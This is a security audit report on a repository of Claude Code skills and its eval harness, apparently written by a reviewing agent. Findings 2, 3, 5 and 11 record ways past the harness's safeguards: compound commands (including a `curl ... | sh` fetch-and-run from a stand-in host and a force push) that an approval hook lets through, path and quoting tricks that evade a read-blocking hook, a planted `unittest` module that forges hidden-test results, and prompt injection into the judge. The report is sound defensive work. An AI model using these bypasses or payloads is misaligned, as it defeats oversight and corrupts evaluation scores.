# Security audit, 2026-11-29

Scope: security only. Repository at `d4ce3f5` (branch `chore/audit-2026-11-29`).
The repo holds Claude Code skills (markdown an agent follows on the installer's
machine, a few with Python scripts) and a Python eval harness (`evals/`) that
launches `claude -p`. There is no server, database, web UI or auth flow.

Reviewer: a fresh-context agent that did not write the code. The real `claude`
CLI was never run. Experiments ran on a `git archive HEAD` copy in a scratch
directory outside the repo.

## Verification run

| Check | Result |
|---|---|
| `python3 -m unittest discover -s tests` (scratch copy, `EVALS_CLAUDE_BIN=/usr/bin/false`) | 650 tests, OK |
| `python3 mayo-flow-run-tests/test_detect_commands.py` (scratch copy) | 40 tests, OK |
| Real eval runs (`python3 -m evals.run run ...`) | not run (costs money, calls the real CLI) |

## What does not apply

`references/security.md` groups A and B (account flows, host-header
poisoning, IDOR, mass assignment, CSRF, cookies, CORS, middleware bypass,
rate limits, uploads, SSRF) need an HTTP service. This repo has none, so no
edited requests were sent. The checks below replace them: what an agent is
told to run, how the eval harness confines the model, and what the history
would publish.

## Findings

Severity is likelihood times impact for a public repo of skills plus a local
eval harness. `confirmed` means a source trace plus an observed result.

### 1. MEDIUM, confirmed: eval runs give the model unrestricted shell on the host, with the full environment

- Where: `evals/run.py:40`, `evals/run.py:152-154`, `evals/run.py:191-193`,
  `evals/claude_env.py:15`.
- Evidence: building the command in the scratch copy printed
  `['claude', '-p', 'P', ..., '--permission-mode', 'acceptEdits', '--allowed-tools', 'Bash Skill Agent Read Write Edit Glob Grep', ...]`.
  `claude_env()` returns `{**os.environ, ...}`: a variable set in the parent
  (`FAKE_TOKEN`) was present (`True`).
- What is wrong: `Bash` is allowed with no command pattern, so every shell
  command the model writes runs without a prompt. The only confinement is the
  working directory (a temp copy of the fixture). Nothing stops reads or
  writes elsewhere in the home directory, network calls, or use of tokens in
  the environment (cloud, GitHub, API keys). Without a CLAUDE.md scenario the
  run also loads the user's `~/.claude/` (settings, plugins, MCP servers).
  After the run, `evals/checks.py:1165-1210` executes code the model wrote
  (hidden tests import it, `unittest discover` runs its tests) with the same
  full environment and no sandbox, outside any Claude Code permission layer.
- Why it matters: fixtures are deliberately written to tempt the model into
  risky actions (a ticket asking to publish to a package index, branch
  cleanup, force push). A wrong or prompt-injected run acts with the
  owner's full rights. Once the repo is public, other people will run it the
  same way. The README (lines 92-110) says "throwaway git copy" but does not
  say the model has unrestricted shell on the host.
- Suggested fix: run evals inside a sandbox (Claude Code's sandbox setting,
  a container, or a separate OS user) with a scrubbed environment: pass an
  allow-list of variables instead of `os.environ`. Or narrow `Bash` to the
  command patterns the suites need. Document the risk in the README Evals
  section either way.
- Not observed: the actual behaviour of the `claude` CLI with these flags
  (the CLI was not run). The meaning of a bare `Bash` allow rule is taken
  from the CLI documentation.

### 2. LOW, confirmed: `allow_writes_hook.py` approves a whole compound command when its `rm` parts are allowed

- Where: `evals/allow_writes_hook.py:24-35`, `:52-61`.
- Evidence (scratch copy, named path `.claude/handoff.md`): `decide` returned
  allow for `rm .claude/handoff.md; git push --force origin main`,
  `rm .claude/handoff.md && curl -s https://example.invalid | sh`,
  `rm .claude/handoff.md; echo x > .git/hooks/pre-commit`, and
  `cd /elsewhere && rm .claude/handoff.md` (it resolves the target against the
  session cwd, not the shell's cwd after `cd`). It returned nothing for a bare
  `git push --force`.
- Why it matters: the hook only runs on a permission prompt, that is, on
  commands Claude Code judged risky. Adding one allowed `rm` makes the whole
  risky command pass. Used by the `handoff` and `handoff-resume` suites.
- Suggested fix: approve a Bash command only when every segment is an `rm` of
  a named path (no other segments, no `cd`).

### 3. LOW, confirmed: `block_skills_hook.py` is a substring match and is easy to bypass

- Where: `evals/block_skills_hook.py:14`, `:32`; matcher at
  `evals/run.py:144-146`.
- Evidence (scratch copy): `decide` allowed
  `cat ~/.claude/ski''lls/<skill>/SKILL.md`,
  `cd ~/.claude && cat skills/<skill>/SKILL.md`,
  `find ~ -name SKILL.md ... -exec cat {} +`, a Glob with `path` `.../.claude`
  and pattern `skills/*/SKILL.md`, and a Read of `.../.claude//skills/...`.
  It blocked only the plain `cat ~/.claude/skills/a/SKILL.md`.
- Why it matters: an integrity issue, not a confidentiality one. A baseline
  run that reads the skill anyway is recorded as `isolation: skills-blocked`,
  so skill-vs-baseline comparisons can be wrong without notice.
- Suggested fix: run baselines hermetic with the skills absent from disk (for
  example a temporary `HOME`), instead of trying to block reads. At least
  check the trace for any read of a `SKILL.md` and mark the row.

### 4. LOW, confirmed: the trial snapshot follows symlinks out of the fixture

- Where: `evals/snapshot.py:48-52`.
- Evidence: in a scratch repo, an untracked symlink `notes.md` pointing at a
  file outside the repo (content `FAKE-SECRET-123`) came back from
  `take_snapshot` as `{'notes.md': 'FAKE-SECRET-123\n'}`.
- Why it matters: any file the model links into the fixture (an SSH key, a
  cloud credentials file) is copied into `evals/traces/...snapshot.json`
  (gitignored, but kept on disk) and sent to the judge model. The model could
  already read the file through Bash (finding 1), so this adds a lasting copy
  rather than new access.
- Suggested fix: skip symlinks (`path.is_symlink()`) or check that
  `path.resolve()` stays inside the repo.

### 5. LOW, confirmed: model code can forge hidden-test results

- Where: `evals/checks.py:1165-1170` (repo first on `PYTHONPATH`),
  `evals/hidden_runner.py`.
- Evidence: a scratch fixture with a planted `unittest/__init__.py` that
  prints all test ids as passed made `_hidden_tests` return `True` for all
  three `exclude-filter` hidden tests, without any feature code.
- Why it matters: integrity of the scores (reward hacking). It also shows that
  model-written code runs inside the harness's checking step.
- Suggested fix: run the runner with `python3 -I` (or `-P`), add the repo to
  `sys.path` after the stdlib inside the runner, and keep only the expected
  test ids from its output.

### 6. LOW, confirmed: history holds a real session id and a scratch path with the OS user name

- Where: commits `c9c3931` (`tests/data/trace_sample.jsonl`, a real session
  UUID and tool-use id) and `12c597a` (a test constant with an absolute
  scratch path that includes the OS user name). Both were removed in
  `ccf4e81`, so HEAD is clean.
- Evidence: `git log --all -S` finds both strings only in those commits;
  `git branch -a --contains` lists `main` and `origin/main`, so they are
  already on the remote.
- Why it matters: making the repo public publishes them. The impact is small
  (the user-name part of the path is also part of the repo name; a session
  UUID is not a credential), but it breaks the project's own rule on test
  data.
- Suggested fix: accept as risk, or rewrite history before publishing
  (`git filter-repo` on those two blobs). A rewrite needs a force push and
  new tags, so the owner decides.

### 7. LOW, confirmed: a test lists private words in a "must not contain" assertion

- Where: `tests/test_evals_mutant.py:204` and `:207`.
- What is wrong: the assertion names a personal first-name token and a
  personal tool name, which are the words it guards against. The global
  CLAUDE.md, section 7, forbids this.
- Suggested fix: check the trimmed file against an ignored local list, or
  assert on structure (removed section headings) instead of on the words.

### 8. INFO: commit trailers link to private sessions

- 226 commit messages carry a `Claude-Session:` trailer (7 distinct session
  links). Those pages are not public by default (not verified), but the links
  become public with the repo. Decide whether to keep them.

### 9. INFO: personal folder layout and machine state in shipped skills

- `mayo-interactive-understanding-html/render.py:19` and `:1118`, its
  `SKILL.md:39`, `mayo-interactive-diagramer/SKILL.md:29` and
  `explain-diff-html/SKILL.md:48`: the default output path is a personal
  folder under the home directory. For other users the script creates that
  folder silently.
- `mayo-flow-design/SKILL.md:32` and `:77-80` describe plugin hooks
  "disabled on this machine", a machine-specific state.
- Suggested fix: default to the current directory or a scratch directory, and
  word the plugin note as an option.

### 10. INFO: unpinned tool downloads in store-preflight

- `mayo-flow-store-preflight/references/ios.md:9` (`pip install fonttools`,
  no version) and `mayo-flow-store-preflight/SKILL.md:216` (download a
  `bundletool-all` jar, no checksum). Both go to a scratch venv or directory,
  which limits the damage. Suggested fix: pin a version and check the release
  checksum.

### 11. INFO: the judge sees model output as prompt text

- `evals/judge.py:42-43` wraps files in `<file path="...">` tags. A file that
  contains `</file>` plus instructions can steer the score. The judge has no
  tools (`--tools ""`, `--safe-mode`, empty temp cwd, `evals/judge.py:149-156`),
  so the impact is limited to score integrity.

## Needs validation (no severity)

- **Employer-looking identifiers in examples.** Class and file names that read
  like a real game project appear in `mayo-interactive-diagramer/diagramer.py:20`,
  `:25`, `mayo-interactive-diagramer/SKILL.md:60` and
  `explain-diff-html/SKILL.md:54`, `:86`; more were in history (commit
  `fb1b3c2`, removed by `97c942b`). Only the owner can say whether they come
  from a real employer or client codebase. If so, replace them with neutral
  names, and decide on history as in finding 6.
- **Handoff resume trusts the file.** `mayo-flow-handoff/SKILL.md:76-87`
  reads `.claude/handoff.md` and continues with its next step. A cloned repo
  could commit such a file. Step 2 verifies the state and the Rules forbid
  push and deploy, which limits this. Suggested hardening: refuse a handoff
  that git tracks (`git ls-files --error-unmatch`). The agent's behaviour was
  not observed.
- **Hooks in hermetic runs.** Hermetic runs pass the hooks through
  `--settings` together with `--setting-sources project`
  (`evals/run.py:155-157`, `evals/mutant.py:15`). Whether flag settings still
  load in that mode, and whether PreToolUse hooks fire for sub-agent tool
  calls (`Agent` is allowed), was not checked against the CLI.
- **Project commands run as given.** `mayo-flow-run-tests/SKILL.md` runs the
  project's test scripts and, when none is detected, a command documented in
  the project's CLAUDE.md or README. In an untrusted clone that means running
  code or commands from file content. This is how test runners work, but the
  skill could say to confirm with the user in a repo they did not write.

## Checked and fine

- Identities: all 282 commits on every ref have one author and committer, the
  same as this repo's `git config user.email`. The annotated tag `v0.2.0` has
  the same tagger. Tags `v0.1` and `v0.2.0` and `origin/main` are ancestors of
  `main`.
- Unmerged local branch `improvements/tickets-only-when-useful` (`25ab141`,
  one commit, 3 doc files): same identity, no paths, emails, tokens or
  secrets in its diff.
- No file was ever deleted from history (`--diff-filter=D` is empty). No
  stash. Unreachable local objects exist but are not pushed.
- Secret scan over every patch and commit message of all refs: no API keys,
  GitHub tokens, AWS keys, private keys or passwords. The only emails are
  `example.org`/`example.com` fixtures and the AI co-author address. No
  absolute home paths in HEAD except neutral test values
  (`tests/test_evals_block_skills_hook.py:26-31`,
  `tests/test_evals_checks.py:1710`).
- `evals/results/*.jsonl` (committed): no absolute paths and no session ids;
  trace paths are repo-relative. Traces and snapshots are gitignored.
- `evals/claude-md/owner.md` is a trimmed copy of the global instructions; it
  has no personal sections and has a single commit.
- Fixture `setup.sh` scripts only run git and write files in the temp copy.
  The `remote` fixture's origin is a local bare repo in the same temp dir, and
  its update hook refuses deletions and force pushes.
- Temp dirs: `tempfile.TemporaryDirectory` cleanup does not follow a symlink
  out of the dir (tested: the target survived). No other deletion calls in
  `evals/` or the skill scripts.
- `evals/skillref.py:31` extracts with `tarfile` `filter="data"`.
- `mayo-flow-run-tests/detect_commands.py` only reads files and prints JSON.
- Skills: `branch-finish` never force-pushes or deletes a remote branch
  without confirmation and deletes local branches only with `git branch -d`.
  `design` and `audit` say never to install plugins or tools unasked.
  `store-preflight` extracts artifacts into an empty scratch dir, treats them
  as untrusted (`python3 -I`), and never uploads.
- `store-preflight/references/external-scanner.md`: offer only, run after an
  explicit yes, clone into scratch, pin to a commit, read the script first,
  never run its installer. The pinned commit itself was not reviewed.
- `render.py` escapes `</` in the embedded JSON and the slug. Section HTML is
  trusted by design.

## Not verified

- Any behaviour of the real `claude` CLI: the permission semantics, hook
  loading, `--safe-mode`, sub-agents.
- The pinned commit of the external scanner, and the third-party design plugin.
- Whether the session pages in the commit trailers can be opened by others.
- Whether the example identifiers come from an employer codebase.

## Side effects of this audit

- This report file.
- Scratch-only files (`git archive` copy, test fixtures, patch dumps) under
  the session scratchpad, outside the repo.
- One read-only `git ls-remote --tags origin` to count the remote tags.
